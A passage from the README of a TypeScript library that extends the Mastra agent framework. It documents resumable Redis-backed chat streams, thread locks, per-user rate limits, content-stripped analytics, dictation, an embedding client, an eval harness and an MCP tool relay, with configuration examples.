A turn that goes on with an earlier answer (an approved change, a resumed run, a client action's result) streams only what it adds, so its replay alone could open on the result of a tool call it never started. Pass `replayPrefix: replayPrefixOf(body.messages)` to `start()` and a reconnecting reader gets the earlier answer after the turn's `start`, which makes the replay the whole answer; the chat route does this for you.

A new `start()` on a thread whose turn still runs aborts that turn, on this replica or another. A stopped turn gets `stopTimeoutMs` (5 s) to end its stream; after that it ends with an `abort` chunk, so a tool that ignores its abort signal cannot keep the turn open.

The adapters need Redis 6.2 or newer (`SET … GET`). Use `ioRedis(client)` for ioredis. Both adapters open extra connections with `duplicate()`: one subscriber per replica, and one per cross-replica reader (for `XREAD BLOCK`). When the command client cannot duplicate itself (one wrapped to time its commands out), pass the connections separately: `bunRedis(commands, { connect: () => newSubscriberConnection() })`. Sticky sessions keep reconnects on the owner, where they cost nothing.

Use `upstashRedis(client)` for `@upstash/redis`. Upstash has no blocking `XREAD`, so a cross-replica reader polls every `pollMs` (200 ms); pass `() => Redis.fromEnv()` to create the client on first use.

### Thread lock

`createThreadLock` is the `lock` port of `runChatTurn` and `createThreadHandlers`: one turn per thread across replicas, on the same Redis adapter. A second request on the thread is refused with `turn_in_progress`, and a thread is never deleted under a running turn.

```ts
import { createThreadLock } from 'better-mastra/resumable'

const lock = createThreadLock({ redis: bunRedis(redis) }) // or ioRedis, upstashRedis

runChatTurn(request, { lock /* … */ })
createThreadHandlers({ lock /* … */ })
```

A claim is a key only its holder can release (`SET NX PX`, then an owner-checked script), renewed every third of `ttlMs` (30 s) while the turn runs, so a process that dies holds its thread for at most `ttlMs`. Without `redis` it locks within the one process. When Redis does not answer, the turn runs under the process's own lock and the outage is logged: a lock never takes the chat down.


An app that already holds a per-thread lock can keep the locator in the lock's value with `locator: { read, write, expire }`. The locator then lives exactly as long as the lock. `expire` renews it while the turn runs and shortens it to `graceMs` after; leave it out when the lock renews itself. `write` may resolve with the locator it replaced, so a turn still running on another replica is aborted:

```ts
createResumableStreams({
	redis: upstashRedis(() => Redis.fromEnv()),
	locator: {
		read: (threadId) => readLockValue(threadId), // what follows the lock token
		write: (threadId, locator, ttlMs) => writeLockValue(threadId, locator, ttlMs),
		expire: (threadId, ttlMs) => redis.pexpire(lockKey(threadId), ttlMs)
	}
})
```

<details>
<summary>How it works, Redis cost and failure behaviour</summary>

Chunks are buffered in memory (consecutive text, reasoning and tool-input deltas merged) and fanned out to subscribers. A per-thread locator `{ streamId, owner }` in Redis says which replica owns the turn; the owner writes it once it listens on its control channel. Reconnecting to the owner is served from memory. Reconnecting to another replica publishes a spill request on the owner's control channel; on the first request the owner writes its buffer in one `XADD` to the turn's spill stream, then mirrors new chunks in 50 ms batches (first one immediate), one `XADD` at a time so entries stay ordered on HTTP clients too, until a terminal marker. Every reader of the turn, including one that reconnects again, follows that same stream with `XREAD` from the start.

Redis ops for a ~1,500-chunk turn:

| Design | Redis ops |
|---|---|
| Mastra durable agents (`CachingPubSub`: cache write + publish per chunk) | ~3,000–4,500 |
| Coalesced SETEX + PUBLISH | ~600 |
| This, no reconnect | 2 (locator SET … GET, final PEXPIRE) + 1 PEXPIRE per 10 s of turn, +1 PUBLISH when the thread's last turn ran on another replica |
| This, same-replica reconnect | +0 for a running turn, +1 GET for a finished one |
| This, cross-replica reconnect | +1 GET and PUBLISH per reconnect; once per turn +1 XADD per 50 ms batch, 2 EXPIREs and 1 EXPIRE per 30 s; reader XREADs |

Failure behaviour: a buffer over `maxBufferBytes` (2 MB) keeps streaming but new reconnects get 204. If the owner crashes, a cross-replica reconnect gets 204 within 2 s, and a reader already following ends with an `error` chunk after `idleTimeoutMs`; the client reloads the thread from Mastra memory. A reader whose own Redis read fails ends with an `error` chunk too; a failed liveness check is taken as a blip and the reader keeps waiting. If Redis is down, turns still run and same-replica reconnects work; cross-replica reconnects return 204. Finished turns stay resumable for `graceMs` (30 s).

</details>

## Usage and limits (`better-mastra/usage`)

`readUsageBreakdown({ mastra, groupBy, from, to })` gives tokens and recorded cost per user, thread or agent from Mastra's metrics, with `cacheReadTokens` and `cacheWriteTokens` beside the input total.

`withUsage({ llms, sink, onSinkError })` returns `generateText`, `generateObject` and `meterStream` that report every run's tokens and cost to your sink; `meterStream` also takes a finished run's values, such as the turn's `usage`. A sink that throws loses its row: log it with `onSinkError`. `createModelBudget` caps concurrent background model calls per provider and backs off on 429s.

`admitUserRequest` charges one request against every window of a user's operation at once, or refuses it with the seconds until the fullest window has room. The keys hold an HMAC of the user id, never the id itself. Pass a Redis client with a raw `send`, such as Bun's `RedisClient` or hanzio's `createManagedRedis()`. It sends the script by its SHA, loaded once per client, and sends the source again when Redis has forgotten it:

```ts
import { RedisClient } from 'bun'
import { admitUserRequest } from 'better-mastra/usage'

const redis = new RedisClient(process.env.REDIS_URL)

const admission = await admitUserRequest({
	redis,
	secret: process.env.AUTH_SECRET,
	keyPrefix: 'app:ai-usage',
	operation: 'receipt',
	userId,
	windows: [
		{ name: 'minute', seconds: 60, limit: 5 },
		{ name: 'day', seconds: 86_400, limit: 50 }
	]
})
// { kind: 'admitted' } | { kind: 'limited', retryAfterSeconds } | { kind: 'unavailable', error }
```

For another client, pass `runScript: (script, keys, args) => …`, which runs `EVAL`, or an adapter with `eval` (`bunRedis`, `ioRedis`, `upstashRedis`).

`unavailable` means Redis failed or did not answer within `timeoutMs` (3 s), and the choice is yours: let the request through or refuse it. `admissionRefusal` makes it explicit for the turn's `admit`, and a limited request reaches the client with `Retry-After`:

```ts
admit: async (scope) =>
	admissionRefusal(await admitUserRequest({ ...limits, userId: scope.userId }), {
		whenUnavailable: 'admit', // fail open; 'refuse' answers temporarily_unavailable
		onUnavailable: (error) => logger.warn('usage limit unavailable', { error })
	})
```

## Analytics (`better-mastra/analytics`)

For traces and LLM analytics that hold no conversation text.

`new StripContentProcessor()` is a Mastra span processor that removes the input, the output, the request context, and the attributes that carry instructions, prompts and tool schemas, and keeps ids, timings, usage and cost. Put it in `spanOutputProcessors` of every environment but development.

`readModelCalls(steps, modelId)` reads the model calls of a turn from what `sinks.usage` hands over (model, tokens, cache tokens, cost, stop reason), `readTurnTraceId(steps)` the trace Mastra gave the turn, and `totalModelCalls(calls)` adds them up. `posthogGenerations` is a ready `sinks.usage` that sends one `$ai_generation` per model call:

```ts
import { createPostHogCapture, POSTHOG_EU_HOST, posthogGenerations } from 'better-mastra/analytics'

const capture = createPostHogCapture({
	apiKey: process.env.POSTHOG_PROJECT_API_KEY, // nothing is sent without one
	host: POSTHOG_EU_HOST,
	onError: (error, event) => logger.warn('PostHog send failed', { ...event, error })
})

sinks: {
	usage: posthogGenerations({
		capture, // or (event) => posthog.capture(event) with posthog-node
		provider: 'openrouter',
		// undefined for a user who must not be tracked
		identify: (scope, labels) => (scope.analyticsConsent ? { distinctId: scope.userId, sessionId: String(labels.sessionId) } : undefined)
	})
}
```

The sender posts to PostHog's capture API with `fetch` and never throws, so no PostHog SDK is installed. The events carry no input and no output.

## Dictation (`better-mastra/dictation`)

Live speech to text with [Soniox](https://soniox.com). The server issues single-use keys so the account key never leaves it:

```ts
import { issueSonioxTemporaryKey } from 'better-mastra/dictation/server'

app.post('/dictation/key', async () => Response.json(await issueSonioxTemporaryKey({ apiKey: process.env.SONIOX_API_KEY, region: 'eu' })))
```

The client uses `useDictation({ locale, requestKey, microphone, onDictated })` from `/react` (React Native: `audioApiMicrophone(() => import('react-native-audio-api'))`) or `/vue` (browser microphone by default). It returns `phase`, `start`, `stop`, `cancel` and the live transcript.

To dictate into a text field, `useDictationField(text, options)` in Vue (`text` a ref, such as a `defineModel`) or `useDictationField({ value, onChangeText }, options)` in React adds `toggle` and `typedOver`. `toggle` starts dictating after the text the field holds and, pressed again, waits for the last words and stops. Each update rewrites only the dictated tail, and any other change to the field (typing, or sending and clearing it) cancels the dictation. `typedOver` is true while the field holds text the dictation did not write, as when Send takes the microphone's place.

## Embeddings (`better-mastra/embeddings`)

`createEmbedder({ model, cache })` gives `embedQuery` for the hot path (in-process cache in front of a shared Redis one, concurrent calls for one query share a request) and `embedMany` for indexing (batched, bounded concurrency, every vector checked). Reuse one embedder per model for both.

```ts
import { createEmbedder } from 'better-mastra/embeddings'

const embedder = createEmbedder({
	model: openai.embeddingModel('text-embedding-3-small'),
	cache: { get: (key) => redis.get(key), set: (key, value, ttl) => redis.setex(key, ttl, value) },
	maxInputBytes: 8_000, // or maxInputChars
	batchSize: 128,
	batchTokenBudget: { tokens: 250_000 }, // OpenAI caps a request at 300k tokens
	onRejectedInput: { kind: 'null', retryChars: 4_000 },
	telemetry: { recordInputs: false, recordOutputs: false },
	queryTimeoutMs: 10_000,
	queryMaxRetries: 1
})

// Search: rank by keywords alone when the vector is not there within 450 ms.
const query = await embedder.embedQuery(text, undefined, { budgetMs: 450, hedgeAfterMs: 200 })

// Indexing: one vector per text, in order; null for a text the model refused.
const vectors = await embedder.embedMany(chunks, undefined, { abortSignal })
```

Every option is opt-in; without them the embedder behaves as before.

- `maxInputChars` and `maxInputBytes` cut every input, query or document, before it is sent. The byte cap never cuts inside a character, and since a token covers at least one UTF-8 byte it caps tokens in every language. A query is cached under its cut text.
- `batchTokenBudget: { tokens, charsPerToken = 3 }` also closes a batch once its estimated tokens (characters / `charsPerToken`) would pass `tokens`. `batchSize` still caps the count.
- `onRejectedInput` decides what a 400 from the provider does to `embedMany`. `'throw'` (the default) fails the call. `{ kind: 'null' }` splits the batch in halves down to the input at fault, and gives that input `null` while the rest get their vectors; `retryChars` tries it once more cut to that length first. It splits only for a 400 about the text: `isRejectedInput(error)` decides, by default `isRejectedEmbeddingInput`, which reads a 400 whose message or body speaks of the input, its tokens or its length. A 400 about the request, such as an unsupported `dimensions`, throws at once, as do other failures, and so does a batch whose every input comes back rejected. Pass your own `isRejectedInput` when your provider words it otherwise, such as by its error code. With `kind: 'null'`, `embedMany` is typed `(number[] | null)[]`.
- `telemetry` is passed to the AI SDK's `embed` and `embedMany` as it is. Unset, the AI SDK's default applies, which records inputs and outputs whenever a telemetry integration is registered.
- `embedQuery(value, context, { budgetMs })` resolves `null` when the vector isn't there within `budgetMs`, or the request failed (logged). The request runs on, reports its usage and fills both caches, so the next page or the same query answers from memory. Without `budgetMs`, `embedQuery` waits and throws as before.
- `hedgeAfterMs` sends a second request when the first has not answered that long after it went out; the first valid answer wins (a vector of the wrong size does not) and the other is aborted. Set it near your p90 and below `budgetMs`. Concurrent calls share one request, so the call that starts it decides whether it hedges.
- `queryTimeoutMs` aborts a query's request after that long, and fails it then even if the model ignores the abort, so the next call asks again. Set it with `budgetMs`: a request that never answers would otherwise hold every later call for that query.
- `queryMaxRetries` sets how often a query's request is retried after a 429 or 5xx, apart from documents, which keep the AI SDK's own. The default is the AI SDK's 2. `queryTimeoutMs` holds across the retries.
- `onRequest({ kind, inputs, ms, attempt, context, error })` is called as each provider request ends, so an app can log slow queries without a model middleware. `kind` is `'query'` or `'documents'`, `inputs` are the texts sent (after the caps), and `ms` includes the AI SDK's retries. `attempt` is 2 for a hedged second request; the one that lost the race is reported with its abort as `error`. A hook that throws is logged and does not fail the call.

  ```ts
  onRequest: ({ kind, ms, attempt, error }) => {
  	if (kind === 'query' && ms > 300) log.warn('Slow query embedding', { ms, attempt, error })
  }
  ```

- `embedMany(values, context, { onBatch })` calls `onBatch({ indexes, values, embeddings })` as each batch finishes, so an indexer can save batch by batch instead of holding every vector until the end. `indexes` say where the batch's inputs sit in `values`. An async `onBatch` is awaited, so saves share `concurrency`, and one that throws fails the call.

  ```ts
  await embedder.embedMany(chunks.map((chunk) => chunk.text), undefined, {
  	onBatch: ({ indexes, embeddings }) => saveChunks(indexes.map((at, n) => ({ id: chunks[at].id, embedding: embeddings[n] })))
  })
  ```

- Every vector the provider returns is checked: it must not be empty, must have `dimensions` values when that is set, and must hold only finite numbers. One that fails (a `NaN`, `Infinity` or a non-number) throws, as a failed request does.
- `hasCachedQuery(value)` tells whether `embedQuery(value)` answers from this process, from a remembered vector or a request already in flight, so a search can plan for the round trip.

## Evals (`better-mastra/evals`)

Real turns through your production turn, scored by hard checks and an LLM judge. Write an `evals.config.ts`:

```ts
import { defineEvalConfig } from 'better-mastra/evals'

export default defineEvalConfig({
	cases,
	defaultModel: 'google/gemini-3.5-flash',
	promptVersion: '2026-10-01',
	run: (testCase, { modelId }) => runEvalCase(/* your production turn */),
	judge: { version: '1', judge: myJudge }
})
```

```sh
bunx --bun better-mastra-evals --suite smoke --model google/gemini-3.5-flash --model anthropic-direct/claude-sonnet-5-5
```

Several `--model` flags print a model comparison; `--compare` diffs against a saved report.

`runEvalCase` runs one case through an app that already serves `runChatTurn`, with no adapters of your own:

```ts
run: (testCase, { modelId }) =>
	runEvalCase({
		case: testCase,
		modelId,
		cost: llms.cost, // the registry's, as it is
		cleanup: memory, // deletes the thread; a delete that fails is left to the retention sweep
		runTurn: ({ threadId, messages, abortSignal, reportUsage }) =>
			runChatTurn(request, { ...deps, sinks: { usage: (event) => reportUsage(toEvalUsage(event)) } })
		// a `ChatTurnResult` as it is: a refusal fails the turn with its code
	})
```

`toEvalUsage` names no model, so each report is priced as the model under evaluation even when the plan still names the production one.

`caseJudge(judge, { buckets })` turns a `defineJudge` judge into the config's `judge`. It tells the judge what a good answer does, from the case's bucket sentence, its expected tools (`expect.tools`, `expect.anyTool`) and its `expect.expectations`. `caseTask(testCase, { buckets })` builds the same sentence for a judge you call yourself:

```ts
judge: caseJudge(judge, {
	buckets: { answer: 'Answers from what the tools hold, changing nothing.', act: 'Carries out the request.' },
	context: (testCase) => ({ organizationId: personas[testCase.persona].organizationId }) // what `generate` gets
})
```

`checkTrace` (the default `check`) counts a call as a write for `expect: { noWrites: true }` when it was held for approval or answered with the dry-run marker, which every tool that is not tier `read` returns in an eval run. Pass `isWrite` for the client actions that edit something; it adds to those, it does not replace them.

For Mastra's own `runEvals` and dataset experiments:

- `createNoToolErrorsScorer()` scores 1 when no tool call failed. A call that waits for the user's approval is the answer's proposal, not a failure, which `checks.noToolErrors()` from `@mastra/evals` counts it as. `readRunOutput(output)` gives `failedCalls` and `waitingCalls` too.
- `createCalledToolScorer('budget_update')` has the tool's name in its id, so several of them score one run; `checks.calledTool()` scorers share one id and overwrite each other. `createChecksScorer` scores a whole case as one 1 or 0.
- `createExperimentTask({ agent, prepare })` is an experiment `task` that runs each item with a request context you prepared, as your production turn does. An experiment's agent target builds the context from plain values, so a turn plan or a caller kept beside it is missing.

```ts
await dataset.startExperiment({
	task: createExperimentTask({
		agent,
		prepare: async ({ groundTruth, metadata }) => {
			const { requestContext, memory } = await prepareTurnFor(metadata)
			return { requestContext, memory, toolMocks: mocksOf(groundTruth) }
		}
	}),
	scorers: [createNoToolErrorsScorer(), createCalledToolScorer('budget_update')]
})
```

## MCP relay (`better-mastra/mcp-relay`)

Offers a remote MCP server's tools on your own MCP server, so its consumers use them as they use yours. Each call goes to the remote as the user who made it, with headers your server derives for that user. The remote's descriptions, results and instructions pass through unchanged.

```ts
import { createMcpRelay, withRelayedTools } from 'better-mastra/mcp-relay'

// Once per remote, at module scope.
const feedback = createMcpRelay<{ userId: string }>({
	url: new URL('/mcp/reporter', feedbackBaseUrl),
	prefix: 'feedback_', // optional, put before every remote tool's name
	headers: async ({ userId }) => ({ Authorization: `Bearer ${await reporterTokenFor(userId)}` }),
	onError: (error, event) => logger.warn('Feedback relay failed', { ...event, error }) // never gets arguments
})
feedback.warm() // discover at boot, so no request waits for it

// Per request, around whatever registers your own tools (here orpc-fn):
const handler = createMcpHandler(async ({ authInfo }) => {
	const { userId } = authInfo.extra.context
	const server = new McpServer(
		{ name: 'app', version: '1.0.0' },
		{ instructions: `${ownInstructions}\n\n${await feedback.instructions()}`, capabilities: { tools: {} } }
	)
	registerMcpTools(withRelayedTools(server.server, [feedback], { caller: { userId } }), router, options)
	return server
})
```

- `withRelayedTools` keeps your `tools/list` and `tools/call` handlers and answers both with your tools and the relayed ones. A call to one of your tools never reaches a remote. Your server must declare the `tools` capability.
- Nothing reaches the remote until a relayed tool is listed or called, `instructions()` is read or `warm()` is called. Then the relay discovers the remote, without a caller's headers, keeps the answer, and refreshes it in the background once it is older than `discovery.refreshAfterMs` (10 minutes), so a remote's new tools arrive without a restart. On a 2026-07-28 remote each call is then one HTTP request; a 2025-era remote gets an `initialize` per call.
- A remote that is down, or whose whole discovery takes longer than `discovery.timeoutMs` (5 s), leaves your own tools working: the listing has only yours, `instructions()` gives `''`, a call says the service could not be reached, and the relay tries again after `discovery.retryAfterMs` (30 s).
- `known: { tools, instructions }` (such as the list the remote's SDK ships) is offered at once, before any discovery answered, and a call to one of those tools goes to the remote even while discovery fails. Then nothing waits on the remote.
- `tools: { file_feedback: { as: 'send_feedback' } }` offers only the tools you name, under names you choose.
- `hiddenInputs: { app: (caller, { tool }) => caller.app }` removes an input from every listed schema and fills it on each call, for the tools whose schema has it. An object value is cut down to the properties that tool's schema lists for it, without undefined values, so one `app` serves a tool that takes all of it and one that takes only `attachments`. A nested object is cut down the same way, by its own schema. A schema with `additionalProperties: true` (or a schema) gets the whole object. `tool` is the tool as the remote lists it, so the function can skip work the tool does not take.
- A refused credential (401, 403), any other HTTP failure and a remote error come back as a tool error result the agent can read. Only an aborted call throws. Neither the error text nor `onError` repeats the call's arguments.
- `onUnauthorized: (caller, { headers, signal }) => forgetToken(caller, headers)` is called on a 401 with the headers the remote refused. Once it resolves, the call is made again with fresh `headers`, once. A second 401 is a tool error as above. It runs within the call's deadline: `signal` aborts when the call times out or its caller aborts, and the call does not wait for it past then.
- A relayed tool named like one of yours, or like another relay's, fails `tools/list`. Give the relay a `prefix`.
- `relay.tools()` and `relay.callTool(name, args, caller)` are there for a server that registers its tools another way.

`mcpResultText(result, { link?, maxChars? })` is the text an agent reads for a tool result: text blocks as they are, an embedded resource's text, a line per `resource_link` (`link(uri)` writes it), `[image omitted]` for what the model cannot read, and `structuredContent` as JSON when there is no content (a 2024 remote's `toolResult` too). It does not look at `isError`.

The subpath loads `@modelcontextprotocol/client` and nothing from Mastra or the AI SDK, so an app without them can use it: install `better-mastra @modelcontextprotocol/client @modelcontextprotocol/server` (MCP SDK 2.x). Every Mastra and AI SDK peer is optional, so nothing else is installed for it.

### Relayed tools as agent tools (`better-mastra/mcp-relay/mastra`)

`relayTools(relay, options)` gives the relay's tools to your own agent as `defineTool` definitions, under their relayed names, with the remote's description and input schema (`jsonSchemaInput`: the remote checks its own input) and the hidden inputs already left out.

```ts
import { relayTools, type RelayToolsOptions } from 'better-mastra/mcp-relay/mastra'
import { toToolSet } from 'better-mastra/tools'
import { defineRequestContextHolder } from 'better-mastra/turn'

const reporter = defineRequestContextHolder<{ userId: string }>('reporter')

// Once, at module scope: the tools are built once per relay, discovered list and options object.
const feedbackToolOptions: RelayToolsOptions<{ userId: string }> = {
	caller: (requestContext) => reporter.get(requestContext),
	maskErrors: true
}

// Per turn, after `reporter.set(requestContext, { userId })`:
const { tools, toolTiers } = toToolSet([...ownTools, ...(await relayTools(feedback, feedbackToolOptions))])
```

- `caller(requestContext, context)` says who a call acts as. `context` is Mastra's tool execution context, for what only the run knows, such as its messages.
- `tier(tool)` defaults to `'read'` for a tool the remote marks `readOnlyHint`, else `'write'`. `invalidates(tool)` names the data a tool changes.
- A call that worked returns `mcpResultText(result)`, or what `toResult(result, { tool, caller })` makes of it. An error result is thrown as a `ToolRefusal`, so the model reads the remote's message even with `maskErrors`: MCP puts a tool's errors in its result for the model to read, such as "no item has that id". For a remote whose error text should not reach the model (internal details, another party's wording), `remoteErrors: 'error'` throws it as a plain `Error` instead, which `maskErrors` replaces with its sentence and hands to its `onError`. That also masks the relay's own failure sentences (the remote is down, a credential was refused), so the model can no longer tell the user why.
- While the remote cannot be reached and no `known` tools are set, the list is empty and the agent runs without them.

This subpath needs `@mastra/core` as well; `better-mastra/mcp-relay` stays free of it.

## Mastra Studio

`mountStudio({ mastra, prepareRequestContext })` from `better-mastra/hono` mounts Mastra's API for [Studio](https://mastra.ai/docs/studio) on a developer's machine only: off in production, and it answers only local requests.

## License

MIT
